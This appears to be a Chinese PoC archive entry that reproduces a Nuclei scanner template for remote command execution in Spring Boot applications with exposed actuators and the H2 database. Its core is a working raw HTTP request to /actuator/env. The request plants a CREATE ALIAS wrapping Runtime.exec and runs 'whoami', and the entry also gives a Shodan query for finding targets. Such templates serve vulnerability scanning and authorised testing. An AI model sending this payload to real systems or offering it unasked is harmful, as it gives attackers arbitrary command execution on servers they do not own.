---
title: 'springboot-h2-db-rce: Spring Boot H2 Database - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: h2database
product: Spring Boot H2 Database
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/springboot/springboot-h2-db-rce.yaml
biupoc_url: https://poc.biu.life/ti/lFm6uIA-plen-8eplAhy3c44N62GfT8acEFkcjGmRjnT0GsT6zZ_9MTAklXl0deacnFa1H8S-tXLuBsHSkVMKdKOarGUmYtFqbhvSqn-ORF2uR_4cjuk45d38g
references:
- https://github.com/spaceraccoon/spring-boot-actuator-h2-rce
- https://spaceraccoon.dev/remote-code-execution-in-three-acts-chaining-exposed-actuators-and-h2-database/
- https://beaglesecurity.com/blog/vulnerability/spring-boot-h2-database-rce.html
- https://s4e.io/tools/spring-boot-h2-database-remote-code-execution
- https://medium.com/r3d-buck3t/chaining-h2-database-vulnerabilities-for-rce-9b535a9621a2
- https://www.sentinelone.com/vulnerability-database/cve-2021-42392/
- https://www.exploit-db.com/exploits/45506
- https://jfrog.com/blog/the-jndi-strikes-back-unauthenticated-rce-in-h2-database-console/
- https://thehackernews.com/2022/01/log4shell-like-critical-rce-flaw.html
- https://github.com/myh0st/scripts/blob/master/springboot-h2-db-rce.py
- https://github.com/slowmistio/Spring-Boot-Vulnerability-List
---

# springboot-h2-db-rce: Spring Boot H2 Database - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lFm6uIA-plen-8eplAhy3c44N62GfT8acEFkcjGmRjnT0GsT6zZ_9MTAklXl0deacnFa1H8S-tXLuBsHSkVMKdKOarGUmYtFqbhvSqn-ORF2uR_4cjuk45d38g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Spring Boot H2 Database
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Spring Boot H2 Database is susceptible to remote code execution.

## PoC

```yaml
id: springboot-h2-db-rce

info:
  name: Spring Boot H2 Database - Remote Command Execution
  author: dwisiswant0
  severity: critical
  description: Spring Boot H2 Database is susceptible to remote code execution.
  reference:
    - https://spaceraccoon.dev/remote-code-execution-in-three-acts-chaining-exposed-actuators-and-h2-database
    - https://twitter.com/pyn3rd/status/1305151887964946432
    - https://www.veracode.com/blog/research/exploiting-spring-boot-actuators
    - https://github.com/spaceraccoon/spring-boot-actuator-h2-rce
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-78,CWE-94
    cpe: cpe:2.3:a:h2database:h2:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.favicon.hash:116323821
    product: h2
    vendor: h2database
  tags: springboot,rce,jolokia,vuln

http:
  - raw:
      - |
        POST /actuator/env HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
          "name":"spring.datasource.hikari.connection-test-query",
          "value":"CREATE ALIAS EXEC AS CONCAT('String shellexec(String cmd) throws java.io.IOException { java.util.Scanner s = new',' java.util.Scanner(Runtime.getRun','time().exec(cmd).getInputStream()); if (s.hasNext()) {return s.next();} throw new IllegalArgumentException(); }');CALL EXEC('whoami');"
        }

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - '"spring.datasource.hikari.connection-test-query":"CREATE ALIAS EXEC AS CONCAT'
# digest: 490a004630440220087e85df7fae10903c6f4946055dcb08777fb715a61bee5129ccd901087ff150022040afe0630040331c8eb125f94f30fb85733322cab7debd1137b2806a733bcd28:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_springboot-h2-db-rce-spring-boot-h2-database-remote-command-execution.yaml`](../../pocs/2025/2025_springboot-h2-db-rce-spring-boot-h2-database-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/springboot/springboot-h2-db-rce.yaml
- https://github.com/spaceraccoon/spring-boot-actuator-h2-rce
- https://spaceraccoon.dev/remote-code-execution-in-three-acts-chaining-exposed-actuators-and-h2-database/
- https://beaglesecurity.com/blog/vulnerability/spring-boot-h2-database-rce.html
- https://s4e.io/tools/spring-boot-h2-database-remote-code-execution
- https://medium.com/r3d-buck3t/chaining-h2-database-vulnerabilities-for-rce-9b535a9621a2
- https://www.sentinelone.com/vulnerability-database/cve-2021-42392/
- https://www.exploit-db.com/exploits/45506
- https://jfrog.com/blog/the-jndi-strikes-back-unauthenticated-rce-in-h2-database-console/
- https://thehackernews.com/2022/01/log4shell-like-critical-rce-flaw.html
- https://github.com/myh0st/scripts/blob/master/springboot-h2-db-rce.py
- https://github.com/slowmistio/Spring-Boot-Vulnerability-List
